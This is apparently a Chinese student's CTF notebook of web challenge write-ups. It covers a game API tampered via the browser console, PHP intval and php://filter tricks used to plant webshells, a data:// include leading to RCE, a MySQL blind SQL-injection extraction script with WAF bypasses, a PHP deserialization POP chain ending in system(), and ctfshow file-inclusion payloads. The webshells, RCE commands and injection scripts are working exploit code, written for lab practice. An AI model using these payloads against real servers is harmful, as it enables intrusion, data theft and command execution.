只有你需要 POST、加请求头、传请求体、改 cookie 策略的时候，才需要写第二个配置对象
```


## 一.保卫玉米
### 1.解读
![](./images/weekly/screenshot-195717.png)
<font color="red">因为由题可知method(请求方式为GET，又知道只有登记为厨师才能发出接入请求，所以直接在URL拼接/?name=cornguard，登录厨师账号)</font>
![alt text](./images/weekly/screenshot-200033.png)

### 2.尝试发送
构造post请求(用浏览器自带的控制台)
```c
fetch('/join', {
  method: 'POST',
  headers: {
    'X-HTTP-Method-Override': 'POST',
    'Content-Type': 'application/x-www-form-urlencoded'
  },
  body: 'action=join&name=cornguard'
}).then(r=>r.text()).then(t=>console.log(t))
```
详解js浏览器控制台构造规则。
- 第一层.fetch(请求地址, 配置对象)
第一个参数`'/join'`请求发到哪个地址
第二个参数`{...}`配置：方法、头、body
*
*
- 第二层.method — 请求方法
headers — 请求头
请求头	值	作用
X-HTTP-Method-Override	POST	告诉服务器："虽然我发的是 POST，但你要按 POST 逻辑处理"—— 这是本题的绕过关键
Content-Type	application/x-www-form-urlencoded	告诉服务器：body 里的数据是表单格式（key=value&key=value）
表单就相当于bp post包里请求体(相当于页面上的登录框)
*
*
- body 请求体
body: 'action=join&name=cornguard'
body 里就是我们要提交的数据，格式是 `参数名=值&参数名=值`：
`action``join`告诉服务器：我要执行 "加入 / 提交回执" 这个操作`name``cornguard`告诉服务器：我是 cornguard 厨师
*
*
- 第三层 拿到响应
.then(r=>r.text())   // 把响应内容转成文本
.then(t=>console.log(t))  // 打印到控制台

<font color="red">若用http请求则等价于</font>

POST /join HTTP/2
Host: 8080-e107a214-...challenge.ctfplus.cn
Cookie: session=浏览器自动带的
X-HTTP-Method-Override: POST
Content-Type: application/x-www-form-urlencoded
（浏览器自动加的一堆头...）

action=join&name=cornguard


### 3.好处析：
<font color="red">不用找cookie用控制台且会自动带上一些请求头。</font>
输入后
![alt text](./images/weekly/screenshot-201435.png)
得到需用专用浏览器：Corn Terminal
这时要构建UA请求头，可以用浏览器插件Mod
![alt text](./images/weekly/screenshot-200039.png)
构造好后再次发送上面的post请求，得到；
![alt text](./images/weekly/image-11.png)
可以提取到游戏文件源码： src="/static/game.js">，在网页地址后拼接/static/game.js进行查询源码获取游戏过程和接口。

### 4.获取到游戏源码。
![alt text](./images/weekly/image-12.png)
解析其可得；
#### 1.**找到接口**：`/api/start`（开始）、`/api/fire`（攻击）、`/api/state`（状态）`/api/fire`攻击接口地址`method: 'POST'`POST 请求`body: JSON.stringify({damage: battle.default_damage})`传 JSON，伤害值用默认的 35(<font color="red">但服务器端根本没校验，我们可以修改数值为999999</font>)
#### 2.![](./images/weekly/image-13.png)因为有这段代码服务器每隔250ms就会校验一次状态，所以怪不能一次次打，要开始和攻击一起![alt text](./images/weekly/image-14.png)
一共有三波怪
#### 3.<font color="red">**CTF 经验**：游戏类题目**必看前端 JS**，接口和参数全写在里面，找到就能直接调，不用真玩。</font>
#### 4.构造自动循环脚本。
```c
async function autoBattle() {
  await fetch('/api/start', {method:'POST'});
  for (let i = 0; i < 10; i++) {
    let r = await fetch('/api/fire', {
      method:'POST',
      headers:{'Content-Type':'application/json'},
      body: JSON.stringify({damage: 999999})
    });
    let d = await r.json();
    console.log(i, d.message || d.error);
    if (d.flag) {
      console.log('FLAG:', d.flag);
      break;
    }
    if (d.error === 'BATTLE_ENDED') break;
  }
}
autoBattle()
```
<font color="red">解析：这段代码要用js写，在浏览器控制台敲的所有代码，都是 JavaScript。析：
**控制台真正擅长**：找 `console` 里的 flag、改前端变量触发下一步、读页面全局变量、测试 XSS payload 是否执行
**BP 真正擅长**：任意改包（改 Header、签名、参数）、爆破、自动扫描注入点、写插件做**后端逻辑测试**—— 这是控制台做不到的。</font>
(找前端线索 / 读flag / 试XSS  →  浏览器控制台
改请求 / 注入 / 爆破 / 绕校验  →  BurpSuite)
![alt text](./images/weekly/image-15.png)

### 5.解析自动脚本
1. 因为有三波敌人需要攻击所以，需要一个自动攻击脚本包含开始、攻击、接受返回信息。
2. 先定义一个自动攻击函数：async function autoBattle() {
`async` = 这个自动攻击脚本会等服务器回复，不会一直发请求以免服务器反应跟不上导致崩溃。
3. 以POST请求方式开始游戏：await fetch('/api/start', {method:'POST'});
`fetch` 就是让我**手动控制这个动作**：想发什么请求、带什么数据，你自己定。
**fetch = 浏览器发请求的工具**。
4. 攻击请求：for (let i = 0; i < 3; i++) {发送三次循环攻击(服务器响应后才攻击)
5. 每次攻击做的事
```c
let r = await fetch('/api/fire', {
  method:'POST',
  headers:{'Content-Type':'application/json'},
  body: JSON.stringify({damage: 999999})
});
```
await：服务器说打中后才攻击下一次，因为将伤害拉满了，故一次就能打一波。
6. 接收服务器返回数据
```c
let d = await r.json();
console.log(i, d.message || d.error);
```
如果返回flag,就会停
```c
if (d.flag) {
  console.log('FLAG:', d.flag);
  break;
}
```
这一段是为了保险，万一血量太高而不返回结果
```c
if (d.error === 'BATTLE_ENDED') break;
```
7. 最后autoBattle()相当于是启动器，让浏览器自动跑。

### 6.解析基本函数
`function`定义一个 "小功能块"，相当于造一个工具

`autoBattle`给这个工具起个名字，叫 "自动战斗"

`()`括号里留空 = 这个工具不需要你给它任何参数

`{ ... }`大括号里面 = 这个工具具体要做的事

`async`告诉别人：这个工具做事的时候会 "等一下"（等服务器回复），不能急

`r`服务器返回的原始数据（还没整理过的）

`.json()`把服务器返回的数据整理成我们能读懂的格式（JSON）

`await`等整理完，再往下走

`let d =`把整理好的数据存起来，起个名字叫 `d`

`i`现在打到第几轮了（0、1、2...）

`d.message`服务器说的好消息（比如 "目标清除"）

``"或者" 的意思

`d.error`如果没有好消息，就看坏消息（比如 "打输了"）

`console.log()`打印到控制台

JSON.stringify 就是翻译器

### 析：为什么要用 JSON？
因为服务器和浏览器之间只能传**文字**，不能传复杂的数据结构。
JSON 就是一种**大家都约定好的写法**，让两边都能看懂。
### 具体样式
就是一堆**键值对**：

- `"damage"` 是键（名字）
- `999999` 是值
- 中间用冒号连起来
- 每个键值对之间用逗号分开
  - **发出去**（你→服务器）`JSON.stringify({damage: 999999})`把 JS 对象 → 字符串**收回来**（服务器→你）`r.json()`把字符串 → JS 对象
### 8.写一段自动函数要有什么
定义函数（async）
  → 发请求（fetch + method + body）
    → 收返回（r.json()）
      → 判断结果（if 出flag了就停）
        → 循环重复
          → 启动函数（函数名()）


步骤	代码例子	作用
1. 定义函数	async function autoBattle() {}	造一个自动执行的工具
2. 发请求	await fetch('/api/start', {method:'POST'})	告诉服务器我要干嘛
3. 带参数	body: JSON.stringify({damage: 999999})	告诉服务器具体参数
4. 收返回	let d = await r.json()	等服务器回复，解析结果
5. 判断结果	if (d.flag) console.log(d.flag)	看有没有拿到 flag
6. 循环重复	for (let i=0; i<10; i++) {}	多打几次，直到打完
7. 启动执行	autoBattle()	喊一声：开始干活！
<font color="red">后面详细学一下JS编写格式</font>
## web 应需学PHP与JS
![alt text](./images/weekly/image-17.png)
![alt text](./images/weekly/image-18.png)

---

## 二.ezphp(文件写入漏洞)
### 1.源代码：
![alt text](./images/weekly/image-16.png)
### 2.源代码解析：
1`$num == 411413` → die不能直接等于 411413（宽松比较）
2`preg_match("/[a-z\.]/i")` → die不能有字母和点
3`!strpos($num, "0")` → die必须含 0，且 0 不能在第 0 位
4`intval($num, 0) === 411413` → 过关intval 自动判进制后必须等于 411413
5.<font color="red">由 header("Location: death.php");可知这道题至少有两关</font>  
(header：PHP 的一个函数，用来**发 HTTP 响应头**给浏览器。
意思是：**告诉浏览器 "上一关解出后，跳转到 death.php 这个地址"**。)
第一关：`index.php` → 过 intval 校验 → 跳 death.php
第二关：`death.php` → 写 shell → 访问 shell.php 出 flag
#### 关键点：intval 的进制规则

`intval($num, 0)` 意思是：**按数字前缀自动判断进制**：

- `0x` 开头 → 十六进制
- `0` 开头 → 八进制
- 其他 → 十进制
<font color="red">intval按自动进制解析后等于411413要让解析后必须包含0，则应为8进制；411413 的八进制是 `01443425`。
但又要0不在首位所以应加+</font>
5.在php函数中，解析数字时会先识别符号判断正负，后面沿用判断得到的数
+01443425=>01443425=>411413;因为有了+占了零号位，故0在一号位，成功绕过
intval("+123")   // 结果是 123
intval("-456")   // 结果是 -456

6.可知数字是GET请求故在网址后拼接/?num=+01443425
![alt text](./images/weekly/image-20.png)

### 3.第二关
1.解析
因为本题是写**webshell = 网站服务器上的 "后门脚本"**，你上传一个脚本到服务器，以后就能通过浏览器访问它，让服务器帮你执行命令。从而读取系统里的flag
2.<font color="red">构筑webshell原因：题目不会让你直接看 flag。
它是：
1. `include("flag.php")` 把 flag 包含进来
2. 但 flag 存在变量里，不直接显示
3. 你得想办法通过漏洞，让服务器把这个变量的值输出出来

这道题里，我们是通过写 webshell 执行 `cat /flag` 命令读 flag 文件的。</font>

3.**因为有<?php exit;?>无论我们写什么文件都会自动加上`<?php exit;?>`**
![alt text](./images/weekly/image-19.png)

#### 而`<?php exit;?>`的作用

**如果我们没有绕过它,没有用解码器先解码过滤掉php exit后再写入文件，我们写入的文件就会有php exit会让 PHP 代码直接退出，不执行后面的任何内容。**

这会导致webshell后门脚本写不进去，不能让服务器执行我们的脚本内容,拿不到flag

#### 4.绕过方法
需要看懂这段代码，才好构造websell
![alt text](./images/weekly/image-21.png)
<font color="red">1.解析：
file_put_contents(文件名, 内容)
file_put_contents()：php的一个函数，作用是将内容写进filename文件
"."php中是将<?php exit;?>与content连接起来</font>

'/death.向death.php页面发送请求 

2.因此我们可以写这段webshell
fetch('/death.php?filename=php://filter/write=convert.base64-decode/resource=shell.php', {

3.解析：
php://filter	PHP 的伪协议，用来给文件流加过滤器
write=	写文件时启用过滤器
convert.base64-decode	过滤器类型：base64 解码
resource=shell.php	最终写到 shell.php 这个文件
4.作用：
<font color="red">在后面的content拼接后再执行编码
会将<php exit>解码成乱码从而绕过它
PD9waHAgc3lzdGVtKCJjYXQgL2ZsYWciKTs/Pg==
是base64解码后的
```c
<?php system('cat /flag');?>
```
cat/flag,读取flag</font>

PD前面要随便加一个字符
因为base64是4个字符为一组解码
![alt text](./images/weekly/image-23.png)
所以在挑出合法字母后要凑成8个，这样解出来才是乱码从而绕过？php exit;

乱码不被检测原因：
因为 PHP 只认 `<?php` 和 `?>` 之间的内容。

5.由图知我们写的脚本还需用post请求方式
![alt text](./images/weekly/image-22.png)

6. 综上，可写出完整webshell(后门脚本)
格式：
```c
fetch('/death.php?filename=php://filter/write=convert.base64-decode/resource=shell.php', {
  method: 'POST',
  headers: {'Content-Type':'application/x-www-form-urlencoded'},
  body: 'content=aPD9waHAgc3lzdGVtKCJjYXQgL2ZsYWciKTs/Pg=='
}).then(r=>r.text()).then(console.log)
```

### 4.得出flag
![](./images/weekly/screenshot-202325.png)

**要写.php 文件后缀，服务器才会执行里面的 PHP 代码**。

---

## 三 术之尽头
### 1.打开页面是纯静态画廊
![alt text](./images/weekly/image-24.png)
可以得出攻击入口肯定藏在别的地方而
<font color="red">
robots.txt 是网站的 "地图说明"，告诉搜索引擎哪些目录能爬、哪些不能爬。</font>
ps：每个网站都有一个 robots.txt 文件，里面写着：
Disallow: /admin
Disallow: /secret
意思是："告述搜索引擎你别爬这些目录"。

#### 但是网站不想让搜索引擎爬的地方，往往就是藏秘密的地方
### 2.找他的原因
#### CTF 里为什么要找它？

CTF 题目经常把隐藏路径写在 robots.txt 里：

- `Disallow: /flag.php`
- `Disallow: /admin.php`

你一访问 robots.txt，就知道了这些隐藏路径。
![alt text](./images/weekly/image-25.png)

### 3.继续访问/flllaaag.php
![alt text](./images/weekly/image-26.png)
可以得出这是一个陷阱页，真正的入口不在这
### 4.寻找入口(找js文件)
静态页面本身没有按钮、没有输入框，你看不到攻击入口。

但页面加载时会加载 JS 文件，JS 里经常藏着：

- 隐藏的接口地址
- 加密的路径
- 注释掉的提示

#### 查看源码
![alt text](./images/weekly/image-25.png)
看到js文件路径
![alt text](./images/weekly/image-27.png)
打开
![alt text](./images/weekly/image-28.png)
<font color="red">JS 文件里的代码是自动执行的，但它把结果打印到控制台了。
我们直接把这段代码复制到控制台跑一遍，就能看到解码结果。</font>
![alt text](./images/weekly/image-29.png)
看到路径：/truueechallenge.php
拼接到url后看到源码开始二阶段

### 分析源码并解题
#### 1.源码
![alt text](./images/weekly/image-30.png)
```php
$cmd = "<?php @eval($_POST['cmd']); ?>";  // 写死的webshell
```
#### 2：分析校验规则

代码做了什么：

1. 取 `file` 参数的第 25 个字符之后的内容
2. 把这段内容做 base64 解码
3. 解码结果必须等于写死的 webshell
4. 校验通过后，`include $file`

#### 3：构造 payload

`data://text/plain;base64,` 正好 25 个字符！

所以 file 参数 = `data://text/plain;base64,` + webshell 的 base64 编码

webshell：`<?php @eval($_POST['cmd']); ?>`
base64 编码：`PD9waHAgQGV2YWwoJF9QT1NUWydjbWQnXSk7ID8+`

#### 4.控制台发送完整payload
```js
const file = "data://text/plain;base64," + btoa('<?php @eval($_POST[\'cmd\']); ?>');
fetch('/truueechallenge.php?file=' + encodeURIComponent(file), {
  method: 'POST',
  headers: {'Content-Type':'application/x-www-form-urlencoded'},
  body: 'cmd=system("id");'
}).then(r=>r.text()).then(console.log)
```
注意要用encodeURIComponent
因为 URL 里的 `+`、`;`、`/` 等字符会被浏览器解析错，所以要编码。
#### 5.先查RCE是否执行成功，自己是什么权限
![alt text](./images/weekly/image-31.png)
析：`btoa()` 自动生成 base64
##### `uid=33(www-data) gid=33(www-data) groups=33(www-data)` 解释

(1)这是 Linux 的 `id` 命令返回的结果，说明**我们现在是以 www-data 用户身份在服务器上执行命令**。

部分	                 -------- 意思
uid=33	                -------用户 ID 是 33
(www-data)	            ------用户名是 www-data
gid=33	                ------用户组 ID 是 33
groups=33(www-data)	    ------所属的用户组是 www-data

##### (2)www-data 是什么用户？
**就是运行 Web 服务（Apache/Nginx）的用户。**
它的权限很低：

- 能读网站文件
- 能执行一些基本命令
- 但不能读 root 的文件
- 不能改系统配置
#### 6.再查flag在哪、需要什么权限(便于后序提权)
##### 1.查询位置
```text
cmd=system("find / -iname '*flag*' 2>/dev/null");
```
![alt text](./images/weekly/image-33.png)
只有最后一个 `/tmp/flag` 是题目特意放的
得出在/tmp/flag

##### 2.查权限(ls)
```text
cmd=system("ls -la /tmp/flag; ls -la /var/www/html/");
```
![alt text](./images/weekly/image-35.png)
#### 3.
1. 提权：往 primary 放 -L 文件和软链，等 root 的 cp 循环复制 flag 到 marstream
2. 访问 /marstream/a 拿 flag(因为服务器一直卡住，第一遍过了，第二遍不行故没有图片了，只有大概思路)









---

## 四 丹特丽安の書架（藏书检索）

**考点**：MySQL 布尔盲注 + WAF 关键字绕过

### 一步步操作



1. 确认注入点：
   - ?id=6' && 1=1 && '1'='1  → HIT
   - ?id=6' && 1=2 && '1'='1  → MISS
   - Oracle：响应里 <meta name="x-verdict" content="HIT|MISS">

2. WAF绕过（血泪教训）：
   - AND 被拦 → 必须用 &&
   - select → /*!select*/
   - from → /*!from*/
   - limit → /*!limit*/

3. 枚举：
   - 当前数据库有 security 表
   - security 表有多行！（之前一直LIMIT 1只看第一行假数据）

4. 逐行扫描找含 { 的行：
```c
   for offset in 0..9:
     instr((/*!select*/ syc_flag /*!from*/ security /*!limit*/ offset,1),'{')>0
   → offset=5（第6行）HIT！

5. 逐位提取flag：
   开头确认 SYC{，长度41
   逐字符匹配小写字母+数字+_-}
```

**自动提取脚本**：



```
import urllib.request, urllib.parse, re

base = "http://目标地址/"
S = "/*!select*/"; F = "/*!from*/"; L = "/*!limit*/"

def verdict(idv):
    url = base + "?" + urllib.parse.urlencode({'id': idv})
    for _ in range(3):
        try:
            r = urllib.request.urlopen(url, timeout=8)
            h = r.read().decode('utf-8', 'ignore')
            v = re.search(r'name="x-verdict" content="([^"]*)"', h)
            if v: return v.group(1)
        except: pass
    return "ERR"

def q(expr):
    return verdict(f"6' && ({expr}) && '1'='1")

e = f"{S} syc_flag {F} security {L} 5,1"

# 长度二分
lo, hi = 30, 50
while lo+1 < hi:
    mid = (lo+hi)//2
    if q(f"length(({e}))>{mid}") == "HIT": lo = mid
    else: hi = mid
ln = lo + 1

# 逐位匹配
charset = "abcdefghijklmnopqrstuvwxyz0123456789_-}"
flag = "SYC{"
for p in range(5, ln+1):
    for c in charset:
        if q(f"substr(({e}),{p},1)='{c}'") == "HIT":
            flag += c
            break
    print(flag, flush=True)
```
---
## 五 ezpop

## 1. 源码（关键部分）

```php
class A {
    public $user; public $sign;
    public function __construct($u,$s){ $this->user=$u; $this->sign=$s; }
    public function __destruct(){ echo "Welcome...!<br>"; echo "Profile signature: ".$this->sign."<br>"; }
}
class B {
    public $action;
    public function __wakeup(){ $this->action = null; }   // ← 陷阱1
    public function __toString(){
        if(!is_object($this->action)||!method_exists($this->action,'__invoke')) return '';
        $func=$this->action; return (string)$func();
    }
}
class C { public $target; public $method;
    public function __invoke(){
        if(!is_object($this->target)||!is_string($this->method)) return '';
        if(!method_exists($this->target,'__call')||method_exists($this->target,$this->method)) return '';
        $m=$this->method; return $this->target->$m();      // 调 D 不存在的 -> __call
    }
}
class D { public $next; public $property;
    public function __call($n,$a){
        if(!is_object($this->next)||!is_string($this->property)) return '';
        $p=$this->property; return $this->next->$p;        // 访问 E 不存在属性 -> __get
    }
}
class E { public $sink; public $cmd;
    public function __get($n){
        if(!($this->sink instanceof F)) return;
        $this->sink->flag_trigger = $this->cmd;            // 触发 F::__set
    }
}
class F {
    private $flag_trigger;
    public function __set($name,$value){
        if($name!=='flag_trigger') return;
        system($value);                                    // ← sink，命令执行
    }
}

function filter($data){ return str_replace("admin","hacker",$data); }
// 入口：$entry = new A($_GET['user'], $_GET['sign']);
//       $ser = serialize($entry); $escaped = filter($ser); unserialize($escaped);
```
### 2. 漏洞点分析

- **字符逃逸（增字节逃逸）**：`filter` 把 `admin`(5字节) 替换成 `hacker`(6字节)，每个 `admin` 多出 **1 字节**。
- 反序列化时按**声明长度**读取字段值，替换后内容变长，多出的字节会“溢出”到下一个字段，从而**篡改后续字段结构**。
- 利用方式：在 `user` 里塞 `N` 个 `admin`，多出 `N` 字节，用这 `N` 字节吞掉 `";s:4:"sign";`，把 `sign` 改造成我们注入的对象。

### POP 链（最终 sink：system）

```
A::__destruct  (echo sign -> 触发 B::__toString)
  → B::__toString  ($action() -> 触发 C::__invoke)
    → C::__invoke  (调用 D 上不存在的方法 -> 触发 D::__call)
      → D::__call   (访问 E 上不存在的属性 -> 触发 E::__get)
        → E::__get   ($sink->flag_trigger = $cmd -> 触发 F::__set)
          → F::__set (system($value) 命令执行)
```

---

### 3. 构造过程（关键坑逐个排）

### 坑1：B 的 `__wakeup` 会把 action 置 null

必须**绕过 __wakeup**。经典手法（CVE-2016-7124）：序列化对象**声明的属性数 > 类实际属性数**，则 __wakeup 不触发。
B 类只有 1 个属性，所以写 `O:1:"B":2:{...}`（声明 2 个，实际只列 action）。

### 坑2：F 的私有属性 `flag_trigger`

`E::__get` 里 `$this->sink->flag_trigger = $cmd` 要触发 `F::__set`，且 `instanceof F` 要成立。
私有属性序列化必须带 `\x00类名\x00` 前缀，长度实测 15：

```
O:1:"F":1:{s:15:"\x00F\x00flag_trigger";N;}
```

### 坑3（核心）：字符逃逸的 N 值 & 尾巴覆盖

**错误公式**（之前一直没通）：`inject = '";s:4:"sign";'`，再把 B 串拼后面，`N = len(inject)+len(b)+1` → 溢出量比 B 串还长，B 被吃掉，sign 解析为空/乱。

**正确做法**：

1. `inject` 要**自含完整内容**，且 `N = len(inject)`，这样溢出量刚好等于 inject。
2. inject 结尾必须加 `;}` **关闭 A 对象**，让原生尾巴 `";s:4:"sign";s:1:"x";}` 变成“尾随垃圾”被忽略——否则原生 sign 字段会**覆盖**我们注入的 sign。
3. sign 字段要**直接跟对象**，不能包成字符串：
   - `s:203:"O:1:\"B\":...` → sign 是“字符串”，echo 不触发 __toString
   -  `O:1:"B":...` 直接作为 sign 值 → sign 是对象，A::__destruct echo 时触发链

### 最终公式

```python
payload = 'O:1:"B":2:{s:6:"action";' + C_chain + '}'
inject  = '";s:4:"sign";' + payload + ';}'
N       = len(inject)                       # 溢出字节数
user    = 'admin' * N + inject
sign    = 'x'                               # 会被原生尾巴覆盖成尾随垃圾，无影响
```
## 4. 完整 payload 生成（Python）

```python
import urllib.request, urllib.parse, re, html

base = "http://80-0818ccbf-7e1a-47f9-adea-5c66f619af4f.challenge.ctfplus.cn/"

cmd = "cat /flag"                       # 注意：直接写 shell 命令，不要写 system('...')

f = 'O:1:"F":1:{s:15:"\x00F\x00flag_trigger";N;}'   # 私有属性长度 15
e = 'O:1:"E":2:{s:4:"sink";' + f + 's:3:"cmd";s:%d:"%s";}' % (len(cmd), cmd)
d = 'O:1:"D":2:{s:4:"next";' + e + 's:8:"property";s:1:"x";}'
c = 'O:1:"C":2:{s:6:"target";' + d + 's:6:"method";s:1:"x";}'
payload = 'O:1:"B":2:{s:6:"action";' + c + '}'       # B 声明 2 属性绕 __wakeup

inject = '";s:4:"sign";' + payload + ';}'           # 带尾闭，防原生 sign 覆盖
N = len(inject)
user = 'admin' * N + inject
sign = 'x'

url = base + "?user=" + urllib.parse.quote(user) + "&sign=" + urllib.parse.quote(sign)
r = urllib.request.urlopen(url, timeout=25)
txt = html.unescape(re.sub('<[^>]+>', '', r.read().decode('utf-8','ignore')))
idx = txt.rfind('w(')
print(txt[idx+1:] if idx != -1 else txt[-800:])
```

### 执行结果（链完整触发）

```
Welcome to Geek_Challenge2026!？！强强？！666，还有第二关马上就到了还有一步
RCE:SYC{18380c2d-491b-4992-bd2d-0c11b041f291}
```

（用 `cmd="id"` 可验证 RCE：`uid=33(www-data) gid=33(www-data)`）

---

## 5. 知识点小结（Web 反序列化）

| 考点          | 要点                                                         |
| ----------- | ---------------------------------------------------------- |
| 字符逃逸        | 过滤使长度+1 时用 `admin` 填充溢出；**N = len(inject)**，inject 自含完整字段  |
| 逃逸收尾        | 注入字段后加 `;}` 关闭对象，原生尾巴变尾随垃圾，防字段覆盖                           |
| __wakeup 绕过 | 序列化声明属性数 > 类实际属性数（如 `O:1:"B":2:{...}`）                     |
| 私有属性        | 序列化带 `\x00类名\x00` 前缀，长度按实际字节数                              |
| POP 链       | `__destruct→__toString→__invoke→__call→__get→__set→system` |
| 命令注入        | `system($value)` 时 value 直接写 shell 命令，不要包成 `system('...')` |

---
# 四.CTFshow
## 文件包含漏洞
### <font color="red">文件包含会用到php伪协议相关知识，我在此做一个补充</font>

# PHP 伪协议（Wrapper）学习笔记

> 伪协议：PHP 提供的特殊"资源访问路径"，常用于文件包含、读文件、反序列化等漏洞利用。

#### 一、CTF 高频伪协议（必须掌握）

| 协议 | 作用 | CTF 利用 | 关键条件 |
|---|---|---|---|
| `php://filter` | 读取文件时套用过滤器 | 读源码（base64 套出）⭐最常用 | 无特殊条件，本地可用 |
| `php://input` | 读取 POST 的原始数据 | include 时执行 POST 里的代码 | include 需 `allow_url_include=On` |
| `data://` | 把内容直接当数据 | 直接执行代码 | include 需 `allow_url_include=On` |
| `phar://` | 访问 PHP 归档（.phar） | 配合反序列化（phar 反序列化） | 本地可用 |
| `zip://` | 访问压缩包内文件 | 绕过上传/包含，读压缩包内文件 | 本地可用 |
| `file://` | 访问本地文件 | 读任意文件（如 file:///etc/passwd） | 默认可用 |

#### 二、php:// 家族完整成员

| 子协议 | 作用 |
|---|---|
| `php://filter` | 文件内容过滤（CTF 核心） |
| `php://input` | 读 POST 原始请求体 |
| `php://output` | 只写流，往输出缓冲区写数据 |
| `php://stdin` | 标准输入 |
| `php://stdout` | 标准输出 |
| `php://stderr` | 标准错误 |
| `php://memory` | 内存中的临时流 |
| `php://temp` | 临时文件流（内存不够时写磁盘） |
| `php://fd` | 直接访问文件描述符 |

#### 三、远程/网络类协议

| 协议 | 作用 | 条件 |
|---|---|---|
| `http://` | 访问 HTTP 资源 | `allow_url_fopen=On`，include 需 `allow_url_include` |
| `https://` | 访问 HTTPS 资源 | 同上 |
| `ftp://` | 访问 FTP | 同上 |
| `ftps://` | 访问加密 FTP | 同上 |

#### 四、压缩/归档类

| 协议 | 作用 |
|---|---|
| `zlib://` | zlib 压缩流 |
| `compress.zlib://` | gzip 压缩 |
| `compress.bzip2://` | bzip2 压缩 |
| `zip://` | zip 压缩包 |
| `phar://` | PHP 归档 |
| `rar://` | RAR 压缩包（需扩展） |

#### 五、其他/特殊类（了解即可）

| 协议 | 作用 |
|---|---|
| `glob://` | 按通配符模式查找文件路径 |
| `expect://` | 执行命令流（需 expect 扩展，可直接 RCE） |
| `ssh2://` | SSH 连接（需扩展） |
| `ogg://` | 音频流（需扩展） |

#### 六、两个关键配置

| 配置 | 默认 | 影响 |
|---|---|---|
| `allow_url_fopen` | On | 控制 http/ftp/input 等远程读取 |
| `allow_url_include` | Off | 控制 include 能否用 data/input/http 等 |

> 记忆：**本地协议**（file、php://filter、phar、zip）不受这两个限制；**远程/URL 协议**（data、http、input）受影响。
读源码 → php://filter
读本地文件 → file://
执行代码 → data:// 或 php://input
反序列化 → phar://





---
## 78题
### 1.源码
![alt text](./images/weekly/image-36.png)
### 2.解读
```text
$_GET['file']:GET传参，取地址栏中file=后面的数据
$file=$GET_['file']:将取到的值传入$file变量中
`include` 的作用：读入并执行指定的文件。
include($file):执行我们写入的文件，在GET中也就是file=后面的值
```
### 3.尝试攻击
#### 这是一个最简单的文件包含漏洞
没过滤、没拼后缀，意味着**直接包含就能读**，连 `php://filter` 都不一定需要。 
##### 1.先尝试直接包含flag文件
地址栏后拼接
?file=flag.php
?file=flag
?file=/flag
<font color="red">发现均不行

##### 1.尝试php伪协议：
原理：如果直接包含读不到（比如 flag 藏在一段 PHP 代码里，被当作代码执行了），就用 filter 把源码套出来：</font>
拼接：?file=php://filter/read=convert.base64-encode/resource=flag.php
拿到被base64编码后的flag
![alt text](./images/weekly/image-37.png)
#### 4.解码
用CyberChef解码
![alt text](./images/weekly/image-38.png)
#### 5.原理解析:

##### 1.<font color="red">浏览器内置php解析器，浏览器不会将执行的php代码呈现在页面上，但用解码器将其破坏使之不再被当成php文件执行就能呈现在页面上了</font>
2.flag 常常藏在 `.php` 文件的源码里（比如 `$flag="..."` 是赋值，不会输出）。直接包含只能 "执行" 看不到赋值；用 base64 过滤器**把源码变成文本套出来**，就能看到那个赋值语句里的 flag 了。

---
## 79题
### 1.源码
```php
<?php

/*
# -*- coding: utf-8 -*-
# @Author: h1xa
# @Date:   2020-09-16 11:10:14
# @Last Modified by:   h1xa
# @Last Modified time: 2020-09-16 11:12:38
# @email: h1xa@ctfer.com
# @link: https://ctfer.com

*/


if(isset($_GET['file'])){
    $file = $_GET['file'];
    $file = str_replace("php", "???", $file);
    include($file);
}else{
    highlight_file(__FILE__);
}
```
### 2.解析
```php
$file = str_replace("php", "???", $file);
```
str_replace是php函数：<font color="blue">
str_replace(查找值, 替换值, 被搜索的字符串, 替换次数)
此函数对大小写敏感不会过滤PHP</font>

作用:<font color="red">是将$file后面内容中的php换成???再返回</font>
这样就形成了一个简单的过滤
### 3.尝试攻击
1.在地址栏写/?file=PHP://filter/read=convert.base64-encode/resource=flag.PHP
返回错误原因：linux对大小写敏感文件名应是php才对

2.也许文件名不是php;尝试/?file=flag.txt
返回错误

##### 3.<font color="red">用Linux命令读取有什么文件，flag文件在哪里</font>

输入/file=data://text/plain,<?system("ls");?>
发现有返回，<font color="red">short_open_tag是开启了的,若未开启用?file=data://text/plain,<?=system("ls");?>
</font>
![alt text](./images/weekly/image-39.png)
确认了flag在flag.php文件中

### 4.如何绕过过滤
因为用filter协议压根读不到文件，都被过滤了
<font color="red">所以直接用data协议将代码直接喂给include，再用system命令执行</font>
<font color="blue">
```text
故可以构造出
/?file=data://text/plain,<?="base64 flag.ph?"?>
```
![alt text](./images/weekly/image-40.png)
解码：
![alt text](./images/weekly/image-41.png)
解析手段：
<font color="red">
1.ph?：    ?为通配符，通配php


2. 写法 1：纯文本格式

```
data://text/plain,内容
```

- `text/plain`：声明后面是纯文本
- `,`（逗号）：分隔符
- 后面跟具体内容

 写法 2：base64 编码格式

```
data://text/plain;base64,Base64编码内容
```

- 用分号 `;` 加 `base64` 标记
- 后面跟 base64 编码后的字符串，PHP 会**先自动解码再执行**

> 
> 当代码里有特殊字符（引号、尖括号、空格）容易出问题时，用 base64 写法更稳。
>
3.`<?=` 是 PHP 的**短输出标签**，是 `<?php echo` 的简写。
写法等价于`<?= 变量 ?>`=`<?php echo 变量; ?>`
因其不含php故不会被过滤
</font>

### 5.总结
此题用data协议其实存在侥幸，因为php配置项allow_url_include刚好是开启的
才能用，但这题本身也是简单的文件包含其配置打开也是必然的了。</font>
##### 1.做一下PHP配置项简单的介绍
它是 `php.ini` 里的一个**开关**，控制 **include/require 能不能包含 URL 形式的内容**（比如 `data://`、`http://`、`php://input`）。

---

## 80题
### 1.源码
```php
<?php

/*
# -*- coding: utf-8 -*-
# @Author: h1xa
# @Date:   2020-09-16 11:25:09
# @Last Modified by:   h1xa
# @Last Modified time: 2020-09-16 11:26:29
# @email: h1xa@ctfer.com
# @link: https://ctfer.com

*/


if(isset($_GET['file'])){
    $file = $_GET['file'];
    $file = str_replace("php", "???", $file);
    $file = str_replace("data", "???", $file);
    include($file);
}else{
    highlight_file(__FILE__);
}
```
### 2.解析
由
```php
$file = str_replace("php", "???", $file);
$file = str_replace("data", "???", $file);
```
可知其将上面的两条路都堵死了，但由于str_replace是区分大小写的我们先尝试一下绕过。
### 3.尝试
```text
url后拼接/?file=DATA://text/plain,<?system<"ls">;?>
```
<font color="red">发现显示
![alt text](./images/weekly/image-42.png)
operation failed ：操作失败(allow_url_include关闭了)
显示了DATA：大写绕过成功了。
</font>

### 4.我的思路
